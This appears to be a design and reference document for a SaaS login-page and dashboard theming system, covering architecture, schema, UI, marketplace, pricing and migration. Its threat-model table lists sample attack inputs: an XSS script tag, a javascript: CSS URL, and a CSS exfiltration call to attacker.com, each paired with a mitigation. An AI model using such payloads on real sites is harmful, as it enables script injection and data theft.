# 📖 NEXORA Ultimate Customization System — Complete Analysis & Reference

> The definitive reference for every detail of the enterprise customization system.
> This document answers: **What will it look like? How does it work? What are the edge cases? Is it worth it?**

---

## Table of Contents

1. [Executive Summary & Recommendation](#1-executive-summary--recommendation)
2. [Full System Architecture](#2-full-system-architecture)
3. [Database Schema](#3-database-schema)
4. [Settings Provider: Backend Sync Deep Dive](#4-settings-provider-backend-sync)
5. [Login Customizer Studio: Complete UI Spec](#5-login-customizer-studio)
6. [Login Page Layout Engine](#6-login-page-layout-engine)
7. [Component Style Catalog](#7-component-style-catalog)
8. [Theme Marketplace: Full Spec](#8-theme-marketplace)
9. [Security Analysis](#9-security-analysis)
10. [Performance Strategy](#10-performance-strategy)
11. [Edge Cases & Error Handling](#11-edge-cases)
12. [Migration Strategy](#12-migration-strategy)
13. [Pricing & Edition Gating](#13-pricing--edition-gating)
14. [Impact Analysis](#14-impact-analysis)

---

## 1. Executive Summary & Recommendation

### Is This Feature Worth It?

| Factor | Assessment |
|---|---|
| **Market demand** | ⭐⭐⭐⭐⭐ Every enterprise SaaS needs white-labeling |
| **Competitive advantage** | ⭐⭐⭐⭐⭐ No multi-tenant platform offers this level of customization |
| **Upsell potential** | ⭐⭐⭐⭐⭐ Premium themes = recurring revenue |
| **User retention** | ⭐⭐⭐⭐⭐ Deeply customized platforms are harder to leave |
| **Technical complexity** | ⭐⭐⭐ Moderate — mostly frontend, backend is straightforward |
| **Risk** | ⭐⭐ Low — all changes are additive, no breaking changes |

> [!TIP]
> **Strong recommendation: YES, build this.** This is the kind of feature that makes NEXORA a platform, not just an app. It creates a moat against competitors and opens a revenue stream through premium themes.

### What Competitors Offer vs. NEXORA Target

| Feature | Auth0 | Okta | Shopify | Azure B2C | **NEXORA Target** |
|---|---|---|---|---|---|
| Logo/Colors/Name | ✅ | ✅ | ✅ | ✅ | ✅ |
| Custom CSS | ✅ | ✅ | ✅ | ✅ | ✅ |
| Custom HTML | ✅ | ❌ | ✅ | ✅ | ✅ |
| Live preview | ❌ | ❌ | ✅ | ❌ | ✅ |
| Layout templates | ❌ | ❌ | ✅ | ❌ | ✅ |
| Theme marketplace | ❌ | ❌ | ✅ | ❌ | ✅ |
| Dashboard theme control | ❌ | ❌ | ❌ | ❌ | ✅ |
| Component-level styling | ❌ | ❌ | ❌ | ❌ | ✅ |
| Custom fonts | ❌ | ❌ | ✅ | ❌ | ✅ |
| Background image/video | ❌ | ❌ | ✅ | ✅ | ✅ |
| Feature cards editor | ❌ | ❌ | ✅ | ❌ | ✅ |
| Free/paid theme tiers | ❌ | ❌ | ✅ | ❌ | ✅ |
| A/B testing | ❌ | ❌ | ✅ | ❌ | ✅ (Phase 2) |

---

## 2. Full System Architecture

### Overall Data Flow

```mermaid
flowchart TD
    subgraph Backend["⚙️ Backend"]
        DB["Database<br/>TenantSettings"]
        API["REST API<br/>GET/PUT /tenants/settings"]
        THEME_DB["LoginTheme Table<br/>(Marketplace)"]
        SANITIZER["HTML Sanitizer<br/>(HtmlSanitizer NuGet)"]
    end

    subgraph Frontend["🖥️ Frontend"]
        TBP["TenantBrandingProvider<br/>(fetches on login)"]
        SP["SettingsProvider<br/>(merges backend + localStorage)"]
        STUDIO["Login Customizer Studio"]
        LP["Login Page<br/>(rendering engine)"]
        DASH["Dashboard Layout"]
    end

    DB -->|"SQL Query"| API
    THEME_DB -->|"Theme data"| API
    API -->|"JSON response"| TBP
    TBP -->|"tenantDefaults"| SP
    SP -->|"merged settings"| DASH
    TBP -->|"branding data"| LP
    STUDIO -->|"PUT /settings"| API
    STUDIO -->|"postMessage"| LP
    API -->|"CustomHtml"| SANITIZER -->|"Sanitized"| DB
```

### Settings Merge Algorithm

```mermaid
flowchart TD
    START["User Opens App"] --> FETCH["Fetch GET /tenants/my/settings"]
    FETCH --> HAS_BACKEND{"Backend returned<br/>DashboardThemeJson?"}
    HAS_BACKEND -->|"Yes"| PARSE["Parse JSON → tenantDefaults"]
    HAS_BACKEND -->|"No"| USE_PLATFORM["Use platformDefaults only"]
    PARSE --> CHECK_OVERRIDE{"allowUserThemeOverride<br/>= true?"}
    CHECK_OVERRIDE -->|"Yes"| LOAD_LS["Load localStorage settings"]
    CHECK_OVERRIDE -->|"No"| LOCK["🔒 Use ONLY tenantDefaults<br/>(no localStorage)"]
    LOAD_LS --> MERGE["Merge:<br/>localStorage > tenantDefaults > platformDefaults"]
    MERGE --> APPLY["Apply merged settings to UI"]
    LOCK --> APPLY
    USE_PLATFORM --> LOAD_LS2["Load localStorage settings"]
    LOAD_LS2 --> MERGE2["Merge:<br/>localStorage > platformDefaults"]
    MERGE2 --> APPLY
```

**Merge priority (highest → lowest):**
1. `localStorage` (user's personal overrides) — only if `allowUserThemeOverride === true`
2. `tenantDefaults` (backend `DashboardThemeJson`) — set by tenant admin
3. `platformDefaults` (hardcoded in [settings-provider.tsx](file:///e:/Templates/NEXORA/NEXORA-Frontend/src/core/providers/settings-provider.tsx))

---

## 3. Database Schema

### Entity Relationship Diagram

```mermaid
erDiagram
    TENANT ||--|| TENANT_SETTINGS : has
    TENANT_SETTINGS {
        guid Id PK
        guid TenantId FK
        string LogoUrl
        string FaviconUrl
        string PrimaryColor
        string SecondaryColor
        string CompanyName
        string LoginHeadline
        string LoginSubtitle
        string BackgroundType
        string BackgroundValue
        double BackgroundOverlayOpacity
        string LoginLayout
        string LoginCardStyle
        int LoginCardRadius
        string LoginButtonStyle
        string FontFamily
        string HeadlineFontFamily
        string CustomCss
        string CustomHtml
        bool ShowFeatureCards
        string CustomFeaturesJson
        string FooterText
        bool ShowPoweredBy
        string SocialButtonLayout
        string LoginBackgroundImageUrl
        string LoginAnimationStyle
        string DashboardThemeJson
        string AllowedLayoutsJson
        bool AllowUserThemeOverride
    }

    LOGIN_THEME {
        guid Id PK
        string Name
        string Slug UK
        string Description
        string Category
        string PreviewImageUrl
        string ThumbnailImageUrl
        string ThemeDataJson
        bool IsFree
        string RequiredEdition
        decimal Price
        string Currency
        int DisplayOrder
        bool IsActive
        bool IsSystem
        int UsageCount
        datetime CreatedAt
    }

    TENANT_SETTINGS ||--o| LOGIN_THEME : "applied from"
```

### New Fields Summary (added to existing [TenantSettings](file:///e:/Templates/NEXORA/NEXORA-Frontend/src/modules/system/tenants/src/domain/entities/TenantSettings.ts#77-83) entity)

**Login page branding (18 fields):**
```csharp
// Background
[MaxLength(20)]   public string? BackgroundType { get; set; }          // solid/gradient/image/pattern/video
[MaxLength(2000)] public string? BackgroundValue { get; set; }         // CSS gradient / image URL / pattern name
                  public double? BackgroundOverlayOpacity { get; set; } // 0.0-1.0
[MaxLength(500)]  public string? LoginBackgroundImageUrl { get; set; }

// Layout & Card
[MaxLength(30)]   public string? LoginLayout { get; set; }              // split/centered/fullscreen/overlay/minimal
[MaxLength(20)]   public string? LoginCardStyle { get; set; }           // glass/solid/minimal/bordered/floating
                  public int? LoginCardRadius { get; set; }             // 0-32
[MaxLength(20)]   public string? LoginButtonStyle { get; set; }         // rounded/square/pill/gradient

// Typography
[MaxLength(100)]  public string? FontFamily { get; set; }
[MaxLength(100)]  public string? HeadlineFontFamily { get; set; }

// Custom Code
[MaxLength(10000)] public string? CustomCss { get; set; }
[MaxLength(10000)] public string? CustomHtml { get; set; }

// Content
                  public bool ShowFeatureCards { get; set; } = true;
[MaxLength(5000)] public string? CustomFeaturesJson { get; set; }       // [{icon,title,desc}]
[MaxLength(500)]  public string? FooterText { get; set; }
                  public bool ShowPoweredBy { get; set; } = true;
[MaxLength(20)]   public string? SocialButtonLayout { get; set; }       // horizontal/vertical/icon-only
[MaxLength(20)]   public string? LoginAnimationStyle { get; set; }      // none/subtle/particles/gradient-flow
```

**Dashboard theme (3 fields):**
```csharp
[MaxLength(20000)] public string? DashboardThemeJson { get; set; }
[MaxLength(5000)]  public string? AllowedLayoutsJson { get; set; }
                   public bool AllowUserThemeOverride { get; set; } = true;
```

---

## 4. Settings Provider Backend Sync

### Current Flow (❌ Problem)

```mermaid
sequenceDiagram
    participant Browser
    participant localStorage
    participant SettingsProvider

    Browser->>SettingsProvider: Mount
    SettingsProvider->>localStorage: Read DASHBOARD_SETTINGS
    localStorage-->>SettingsProvider: User settings JSON
    SettingsProvider->>SettingsProvider: Merge with defaults
    Note over SettingsProvider: No backend involved!<br/>Every browser has different settings<br/>Tenant admin has zero control
```

### New Flow (✅ Solution)

```mermaid
sequenceDiagram
    participant Browser
    participant localStorage
    participant TenantBrandingProvider
    participant Backend
    participant SettingsProvider

    Browser->>TenantBrandingProvider: Mount (authenticated)
    TenantBrandingProvider->>Backend: GET /tenants/my/settings
    Backend-->>TenantBrandingProvider: {dashboardThemeJson, allowUserThemeOverride, ...}

    TenantBrandingProvider->>SettingsProvider: Pass tenantDefaults

    alt allowUserThemeOverride = true
        SettingsProvider->>localStorage: Read user overrides
        SettingsProvider->>SettingsProvider: Merge: localStorage > tenantDefaults > platformDefaults
    else allowUserThemeOverride = false
        SettingsProvider->>SettingsProvider: Use: tenantDefaults > platformDefaults (ignore localStorage)
        Note over SettingsProvider: 🔒 Admin locked the theme
    end

    SettingsProvider->>Browser: Render with final settings
```

### What `DashboardThemeJson` Looks Like

This is a **partial** [Settings](file:///e:/Templates/NEXORA/NEXORA-Frontend/src/core/providers/settings-provider.tsx#423-502) object. Only keys that the admin explicitly set are included — everything else falls through to platform defaults:

```json
{
  "colorTheme": "indigo",
  "layoutTemplate": "modern",
  "cardStyle": "glass",
  "buttonStyle": "rounded",
  "borderRadius": "large",
  "darkBackgroundTheme": "midnight",
  "animationLevel": "moderate",
  "showFooter": false
}
```

---

## 5. Login Customizer Studio: Complete UI Spec

### Studio Layout

```
┌─────────────────────────────────────────────────────────────────┐
│  ← Back to Settings    Login Page Customizer    [Save] [Discard]│
├──────────────────────┬──────────────────────────────────────────┤
│                      │                                          │
│  ▼ Identity          │                                          │
│    Logo [upload/url] │                                          │
│    Favicon [upload]  │         ┌─────────────────────┐          │
│    Company Name      │         │                     │          │
│                      │         │   LIVE PREVIEW       │          │
│  ▼ Colors            │         │   (iframe)           │          │
│    Primary ████      │         │                     │          │
│    Secondary ████    │         │   Shows the login    │          │
│    Palette suggest   │         │   page exactly as    │          │
│                      │         │   it will appear     │          │
│  ▼ Background        │         │                     │          │
│    ○ Solid color     │         │                     │          │
│    ○ Gradient        │         └─────────────────────┘          │
│    ○ Image [upload]  │                                          │
│    ○ Pattern         │         [💻 Desktop] [📱 Tablet] [📱 Mobile]│
│    Overlay: ████░░░  │                                          │
│                      │                                          │
│  ▼ Layout            │                                          │
│    [Split] [Center]  │                                          │
│    [Full]  [Overlay] │                                          │
│                      │                                          │
│  ▼ Content           │                                          │
│    Headline: [____]  │                                          │
│    Subtitle: [____]  │                                          │
│    ☑ Feature Cards   │                                          │
│    [+ Add Card]      │                                          │
│                      │                                          │
│  ▼ Typography        │                                          │
│    Body: [Inter ▾]   │                                          │
│    Headlines:[Cairo▾]│                                          │
│                      │                                          │
│  ▼ Components        │                                          │
│    Button: [Pill ▾]  │                                          │
│    Card: [Glass ▾]   │                                          │
│    Radius: ████░░░   │                                          │
│                      │                                          │
│  ▼ SSO Layout        │                                          │
│    ○ Horizontal      │                                          │
│    ○ Vertical        │                                          │
│    ○ Icon-only       │                                          │
│                      │                                          │
│  ▼ Footer            │                                          │
│    Text: [________]  │                                          │
│    ☑ Powered by      │                                          │
│                      │                                          │
│  ▼ Custom Code       │                                          │
│    CSS  [editor]     │                                          │
│    HTML [editor]     │                                          │
│                      │                                          │
│  ▼ Themes Gallery    │                                          │
│    [Modern] [Corp]   │                                          │
│    [Minimal][Glass]  │                                          │
│                      │                                          │
│  ▼ Animation         │                                          │
│    ○ None            │                                          │
│    ○ Subtle          │                                          │
│    ○ Particles       │                                          │
│    ○ Gradient Flow   │                                          │
└──────────────────────┴──────────────────────────────────────────┘
```

### Each Panel in Detail

#### 5.1 Identity Panel
| Control | Type | Behavior |
|---|---|---|
| Logo | [ImageUploadField](file:///e:/Templates/NEXORA/NEXORA-Frontend/src/core/ui/image-upload-field.tsx#56-331) | Drag-drop + URL tabs, 2MB max, preview thumbnail |
| Favicon | [ImageUploadField](file:///e:/Templates/NEXORA/NEXORA-Frontend/src/core/ui/image-upload-field.tsx#56-331) | Same, accepts .ico/.png/.svg |
| Company Name | Text input | Updates header, footer, page title in real-time |

#### 5.2 Colors Panel
| Control | Type | Behavior |
|---|---|---|
| Primary Color | Color picker + hex input | Updates button colors, links, accents |
| Secondary Color | Color picker + hex input | Updates gradients, secondary accents |
| **Palette Suggestions** | Clickable swatches | Auto-generates 5 harmonious palettes from primary color |

#### 5.3 Background Panel
| Control | Type | Behavior |
|---|---|---|
| Type selector | Radio group with visual icons | Solid / Gradient / Image / Pattern / Video |
| Solid color | Color picker | Single bg color for branding panel |
| Gradient builder | 2 color pickers + direction selector | Custom gradient with angle control |
| Image upload | [ImageUploadField](file:///e:/Templates/NEXORA/NEXORA-Frontend/src/core/ui/image-upload-field.tsx#56-331) | Background image with overlay |
| Pattern selector | Grid of SVG patterns | Subtle geometric patterns |
| Overlay opacity | Range slider (0-100%) | Darkens background for text readability |

#### 5.4 Content Panel
| Control | Type | Behavior |
|---|---|---|
| Headline | Text input | Big hero text on branding panel |
| Subtitle | Textarea | Description under headline |
| Show Features | Toggle switch | Show/hide feature cards section |
| Feature cards | CRUD list | Each: emoji/icon + title + description |

#### 5.5 Layout Panel
| Control | Type | Behavior |
|---|---|---|
| Layout picker | Visual grid with thumbnails | Click to preview, shows layout name + description |

**Available Layouts:**

````carousel
**Split (Default)**
Form on one side, branding panel on the other.
Best for: Enterprise, corporate.
```
┌──────────────┬──────────────┐
│  BRANDING    │    FORM      │
│  Logo        │  Username    │
│  Headline    │  Password    │
│  Features    │  [Login]     │
│              │  SSO buttons │
└──────────────┴──────────────┘
```
<!-- slide -->
**Centered**
Form centered, branding above.
Best for: Minimal, modern.
```
┌────────────────────────────┐
│                            │
│        [LOGO]              │
│      Company Name          │
│                            │
│     ┌──────────────┐       │
│     │  Username    │       │
│     │  Password    │       │
│     │  [Login]     │       │
│     │  SSO buttons │       │
│     └──────────────┘       │
│                            │
│    © 2026 Company          │
└────────────────────────────┘
```
<!-- slide -->
**Fullscreen**
Background image fills screen, form overlaid.
Best for: Visual brands, photography.
```
┌────────────────────────────┐
│ ████ FULL BG IMAGE ████████│
│ ████████████████████████████│
│ ████ ┌──────────────┐ ████│
│ ████ │  [LOGO]      │ ████│
│ ████ │  Username    │ ████│
│ ████ │  Password    │ ████│
│ ████ │  [Login]     │ ████│
│ ████ └──────────────┘ ████│
│ ████████████████████████████│
└────────────────────────────┘
```
<!-- slide -->
**Overlay**
Glass card floating over background.
Best for: Creative, luxury brands.
```
┌────────────────────────────┐
│ ▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓│
│ ▓▓ ┌─────────────────┐ ▓▓▓│
│ ▓▓ │ ╔═══glass════╗  │ ▓▓▓│
│ ▓▓ │ ║  [LOGO]    ║  │ ▓▓▓│
│ ▓▓ │ ║  Username  ║  │ ▓▓▓│
│ ▓▓ │ ║  Password  ║  │ ▓▓▓│
│ ▓▓ │ ║  [Login]   ║  │ ▓▓▓│
│ ▓▓ │ ╚════════════╝  │ ▓▓▓│
│ ▓▓ └─────────────────┘ ▓▓▓│
└────────────────────────────┘
```
<!-- slide -->
**Minimal**
No branding panel. Clean, fast.
Best for: Developer tools, B2B SaaS.
```
┌────────────────────────────┐
│                            │
│                            │
│        [LOGO]              │
│                            │
│      Username: [_____]     │
│      Password: [_____]     │
│                            │
│        [Login]             │
│                            │
│  ─── or continue with ───  │
│   [Google] [Microsoft]     │
│                            │
└────────────────────────────┘
```
````

#### 5.6 Typography Panel
| Control | Type | Example Fonts |
|---|---|---|
| Body font | Dropdown with preview | Inter, Roboto, Open Sans, Nunito, Poppins |
| Headline font | Dropdown with preview | Cairo, Playfair Display, Outfit, Montserrat |

#### 5.7 Components Panel
| Control | Options | Preview |
|---|---|---|
| Button style | `rounded` / `square` / `pill` / `gradient` | Live button preview |
| Card style | `glass` / `solid` / `minimal` / `bordered` / `floating` | Card preview |
| Border radius | Slider 0-32px | Live preview of all components |

#### 5.8 Custom Code Panel
| Editor | Language | Validation |
|---|---|---|
| CSS editor | CSS (can use textarea initially, Monaco later) | Syntax validation |
| HTML editor | HTML | Server-side sanitization, client-side preview |

---

## 6. Login Page Layout Engine

### How [LoginView.tsx](file:///e:/Templates/NEXORA/NEXORA-Frontend/src/modules/auth/signin/src/presentation/views/LoginView.tsx) Renders Different Layouts

```mermaid
flowchart TD
    START["LoginView receives branding"]
    START --> CHECK{"branding.loginLayout?"}
    CHECK -->|"split"| SPLIT["Render: SplitLayout<br/>50/50 branding + form"]
    CHECK -->|"centered"| CENTER["Render: CenteredLayout<br/>Logo above, form centered"]
    CHECK -->|"fullscreen"| FULL["Render: FullscreenLayout<br/>BG image, form overlay"]
    CHECK -->|"overlay"| OVERLAY["Render: OverlayLayout<br/>Glass card on background"]
    CHECK -->|"minimal"| MIN["Render: MinimalLayout<br/>Clean, no branding panel"]
    CHECK -->|"null/undefined"| SPLIT

    SPLIT --> INJECT["Inject customCss as style tag"]
    CENTER --> INJECT
    FULL --> INJECT
    OVERLAY --> INJECT
    MIN --> INJECT
    INJECT --> FONT["Load Google Font if fontFamily set"]
    FONT --> RENDER["Render final page"]
```

### CSS Injection Safety

```mermaid
flowchart LR
    ADMIN["Tenant Admin<br/>writes CSS"] --> API["API receives CSS"]
    API --> VALIDATE["Server validates:<br/>• Max 10KB<br/>• No @import<br/>• No url() to external<br/>• No javascript:"]
    VALIDATE -->|"OK"| DB["Store in DB"]
    VALIDATE -->|"Rejected"| ERROR["Return 400 error"]
    DB --> FRONTEND["Frontend injects<br/>via scoped style tag"]
```

---

## 7. Component Style Catalog

### How Each Style Affects the Login Page

| Setting | `rounded` | `square` | `pill` | `gradient` |
|---|---|---|---|---|
| **LoginButtonStyle** | `border-radius: 8px` | `border-radius: 0` | `border-radius: 999px` | Gradient background + rounded |

| Setting | `glass` | `solid` | `minimal` | `bordered` | `floating` |
|---|---|---|---|---|---|
| **LoginCardStyle** | `backdrop-blur-xl bg-white/10` | `bg-card` | No background, no border | `border-2` | `shadow-2xl` + offset |

---

## 8. Theme Marketplace: Full Spec

### Theme Lifecycle

```mermaid
stateDiagram-v2
    [*] --> Draft: Admin creates theme
    Draft --> Review: Submit for review
    Review --> Published: Approved
    Review --> Draft: Rejected (with feedback)
    Published --> Archived: Discontinued
    Archived --> Published: Reactivated

    state Published {
        [*] --> Free
        [*] --> Premium
        Free --> Premium: Upgraded
        Premium --> Free: Made free
    }
```

### Theme Upload Flow

```mermaid
sequenceDiagram
    participant SA as Super Admin
    participant API as Backend API
    participant DB as Database
    participant CDN as File Storage

    SA->>SA: Design theme in Studio
    SA->>SA: Click "Save as Theme Template"
    SA->>API: POST /admin/login-themes<br/>{name, description, themeDataJson, previewImage, isFree, price, edition}
    API->>CDN: Upload preview image
    CDN-->>API: Image URL
    API->>DB: INSERT LoginTheme
    DB-->>API: Theme ID
    API-->>SA: 201 Created

    Note over SA: Theme is now in marketplace!

    participant TA as Tenant Admin
    TA->>API: GET /login-themes?edition=Professional
    API->>DB: SELECT WHERE IsActive AND (IsFree OR RequiredEdition <= tenant.edition)
    DB-->>API: [theme1, theme2, ...]
    API-->>TA: Theme gallery data
    TA->>TA: Preview theme in Studio
    TA->>API: PUT /tenants/my/settings<br/>{...theme.themeDataJson}
    API->>DB: UPDATE TenantSettings
    Note over TA: Theme applied!
```

### Theme Data Structure

```json
{
  "id": "uuid",
  "name": "Corporate Glass",
  "slug": "corporate-glass",
  "description": "Premium glassmorphism theme with elegant typography",
  "category": "Professional",
  "previewImageUrl": "/themes/corporate-glass/preview.png",
  "thumbnailImageUrl": "/themes/corporate-glass/thumb.png",
  "themeDataJson": {
    "loginLayout": "overlay",
    "loginCardStyle": "glass",
    "loginCardRadius": 16,
    "loginButtonStyle": "pill",
    "backgroundType": "gradient",
    "backgroundValue": "linear-gradient(135deg, #667eea 0%, #764ba2 100%)",
    "backgroundOverlayOpacity": 0.3,
    "fontFamily": "Inter",
    "headlineFontFamily": "Playfair Display",
    "loginAnimationStyle": "gradient-flow",
    "showFeatureCards": false,
    "showPoweredBy": true,
    "socialButtonLayout": "horizontal"
  },
  "isFree": false,
  "requiredEdition": "Professional",
  "price": 0,
  "currency": "USD",
  "displayOrder": 10,
  "isActive": true,
  "isSystem": true,
  "usageCount": 0
}
```

### Pricing Model

| Tier | Price | Layouts Available | Features |
|---|---|---|---|
| **Free** | $0 | `split`, `centered`, `minimal` | Basic colors, logo, headline |
| **Starter** | Included in plan | + `fullscreen` | + Custom CSS, background image |
| **Professional** | Included in plan | + `overlay` + all layouts | + Custom HTML, fonts, feature cards, themes library |
| **Enterprise** | Included in plan | All + custom layouts | + CSS/HTML injection, analytics, A/B testing, no "Powered by" |

> [!NOTE]
> Themes are NOT separately priced — they are gated by the tenant's **subscription edition**. A tenant on the "Professional" plan gets access to all Professional themes. This aligns with the existing subscription/edition system.

---

## 9. Security Analysis

### Threat Model

| Threat | Vector | Mitigation |
|---|---|---|
| **XSS via Custom HTML** | `<script>alert('xss')</script>` | Server-side HTML sanitization (HtmlSanitizer NuGet). Strip all `<script>`, `<iframe>`, event handlers |
| **CSS injection** | `background: url(javascript:...)` | Block `javascript:` in CSS. Block `@import`. Block `url()` to external domains |
| **Data exfiltration via CSS** | `background: url(attacker.com?data=...)` | Block external URLs in custom CSS |
| **Denial of service** | 100MB custom CSS uploaded | Max 10KB limit on `CustomCss` and `CustomHtml` |
| **Theme supply chain** | Malicious system-created theme | All themes created by super admin only. No user-uploaded themes |

### Sanitization Pipeline

```mermaid
flowchart LR
    INPUT["Raw HTML<br/>from tenant admin"] --> SANITIZE["HtmlSanitizer<br/>(server-side)"]
    SANITIZE --> STRIP["Strip:<br/>• script tags<br/>• iframe tags<br/>• onclick/onload<br/>• javascript: URIs<br/>• data: URIs"]
    STRIP --> ALLOW["Allow:<br/>• div, p, h1-h6, span<br/>• img (src validated)<br/>• a (href validated)<br/>• Classes and IDs"]
    ALLOW --> STORE["Store sanitized<br/>HTML in DB"]
```

---

## 10. Performance Strategy

### Caching Architecture

```mermaid
flowchart TD
    REQUEST["User loads login page"]
    REQUEST --> CACHE{"Tenant branding<br/>in memory cache?"}
    CACHE -->|"Hit"| SERVE["Serve cached branding<br/>(< 1ms)"]
    CACHE -->|"Miss"| DB["Query database"]
    DB --> STORE_CACHE["Store in cache<br/>(TTL: 5 min)"]
    STORE_CACHE --> SERVE

    INVALIDATE["Admin saves settings"] --> CLEAR["Clear cache for tenant"]
```

| Concern | Strategy |
|---|---|
| **Google Fonts loading** | Preload via `<link rel="preconnect">` + `<link rel="stylesheet">`. Use `font-display: swap` |
| **Background images** | Serve via CDN. Lazy load with blur placeholder |
| **Custom CSS size** | Max 10KB. Minified before injection |
| **Theme gallery images** | Thumbnails: 400x300, WebP format, lazy loaded |
| **Settings Provider merge** | Pure computation, no DOM. Runs once on mount |
| **Live preview iframe** | Same-origin, `postMessage` for real-time sync. No full page reload |

---

## 11. Edge Cases & Error Handling

| # | Edge Case | Handling |
|---|---|---|
| 1 | Tenant has no settings record | All fields `null` → use platform defaults everywhere |
| 2 | `DashboardThemeJson` contains invalid JSON | Catch parse error → fall back to platform defaults, log warning |
| 3 | `DashboardThemeJson` has unknown keys | Ignored by frontend (spread operator picks only known keys) |
| 4 | User's localStorage has stale layout template | Validated against `AllowedLayoutsJson`. If not allowed, reset to default |
| 5 | Custom CSS breaks login page layout | Login form has `!important` fallbacks on critical styles. CSS is scoped to `.custom-css-scope` |
| 6 | Custom HTML is empty string vs null | Treat `""` as null (no injection) |
| 7 | Google Font name doesn't exist | `font-display: swap` + generic fallback (`sans-serif`) |
| 8 | Background image fails to load | CSS fallback to `background-color` |
| 9 | Tenant admin deletes logo but favicon remains | Each field is independent. Favicon stays |
| 10 | Super admin changes theme while tenant is using it | Themes are **snapshots** — applied data is copied to [TenantSettings](file:///e:/Templates/NEXORA/NEXORA-Frontend/src/modules/system/tenants/src/domain/entities/TenantSettings.ts#77-83), not referenced. Theme changes don't auto-propagate |
| 11 | RTL language with custom CSS | Custom CSS gets RTL-aware container class (`.rtl .custom-css-scope`) |
| 12 | Multiple browser tabs with different settings after admin change | New settings load on next page refresh. No WebSocket push needed |
| 13 | `allowUserThemeOverride` changed from true → false | On next login, localStorage overrides are ignored. Settings panel shows "Managed by admin" badge |
| 14 | Tenant downgrades plan → loses access to layout | Frontend checks `allowedLayouts`. Restricted layouts show lock icon + upgrade CTA |

---

## 12. Migration Strategy

### Backward Compatibility

```mermaid
flowchart TD
    MIGRATE["Run EF Migration"]
    MIGRATE --> ADD["Add 21 new columns<br/>(all nullable, with defaults)"]
    ADD --> EXISTING["Existing tenants:<br/>All new fields = NULL"]
    EXISTING --> BEHAVE["Behavior:<br/>NULL = use platform defaults<br/>= ZERO impact on existing tenants"]
    ADD --> NEW["New tenants:<br/>Can use all new fields"]
```

> [!IMPORTANT]
> **Zero breaking changes.** All new fields are nullable with sensible defaults. Existing tenants see NO difference until an admin explicitly configures them.

---

## 13. Pricing & Edition Gating

### How It Works With Existing Subscription System

```mermaid
flowchart TD
    TENANT["Tenant"] --> EDITION{"Subscription<br/>Edition?"}
    EDITION -->|"Free"| FREE["Free layouts only:<br/>split, centered, minimal<br/><br/>Features:<br/>• Logo, colors, name<br/>• No custom CSS/HTML<br/>• Powered by NEXORA"]
    EDITION -->|"Starter"| STARTER["Starter layouts:<br/>+ fullscreen<br/><br/>Features:<br/>+ Background image<br/>+ Custom CSS<br/>+ Hide powered by"]
    EDITION -->|"Professional"| PRO["All layouts<br/><br/>Features:<br/>+ Custom HTML<br/>+ Custom fonts<br/>+ Feature cards<br/>+ Theme library<br/>+ Animation styles"]
    EDITION -->|"Enterprise"| ENT["All + Custom<br/><br/>Features:<br/>+ Dashboard theme control<br/>+ Lock user themes<br/>+ Analytics<br/>+ A/B testing"]
```

### How Gating is Implemented

**Backend:** The `AllowedLayoutsJson` is populated based on the tenant's edition when their subscription is created/changed. The entitlements system already handles this.

**Frontend:** The customizer studio checks `allowedLayouts` before rendering layout options. Locked options show a lock icon with "Upgrade to Professional" CTA.

---

## 14. Impact Analysis

### Impact on Existing System

| Area | Impact | Risk |
|---|---|---|
| **Database** | 21 new columns on [TenantSettings](file:///e:/Templates/NEXORA/NEXORA-Frontend/src/modules/system/tenants/src/domain/entities/TenantSettings.ts#77-83) | 🟢 Low — all nullable, no schema break |
| **API contracts** | New fields on existing DTOs | 🟢 Low — additive, old clients ignore new fields |
| **Login page** | New rendering paths | 🟡 Medium — needs thorough testing per layout |
| **Settings provider** | New merge logic | 🟡 Medium — must not break existing localStorage users |
| **Bundle size** | New studio components | 🟢 Low — studio is lazy-loaded, not in main bundle |
| **Performance** | Google Fonts, background images | 🟢 Low — preloading + CDN + cache |
| **Security** | Custom CSS/HTML | 🟡 Medium — requires server-side sanitization |

### Development Effort Summary

| Phase | Files | Effort | Dependencies |
|---|---|---|---|
| Phase 1: ImageUploadField swap | 2 | 30 min | None |
| Phase 2: Backend fields + migration | ~10 | 3 hours | None |
| Phase 3: Frontend types + settings sync | ~8 | 2 hours | Phase 2 |
| Phase 4: Login rendering engine | ~5 | 3 hours | Phase 2 |
| Phase 5: Customizer Studio | ~15 new | 5 hours | Phase 3+4 |
| Phase 6: Theme marketplace | ~8 new | 4 hours | Phase 2 |
| Phase 7: Multi-page branding | ~6 | 3 hours | Phase 2 |
| **Total** | **~54 files** | **~20 hours** | — |

### Recommendation Matrix

| Phase | Priority | Build Now? | Reason |
|---|---|---|---|
| Phase 1 | 🔴 Critical | **YES** | Quick win, fixes UX gap |
| Phase 2 | 🔴 Critical | **YES** | Foundation for everything else |
| Phase 3 | 🔴 Critical | **YES** | Core architecture fix (settings from backend) |
| Phase 4 | 🟠 High | **YES** | Login page needs to render new fields |
| Phase 5 | 🟠 High | **YES** | The star feature — visual customizer |
| Phase 6 | 🟡 Medium | **After launch** | Revenue feature, can come in v1.1 |
| Phase 7 | 🟡 Medium | **After launch** | Nice-to-have, not blocking |
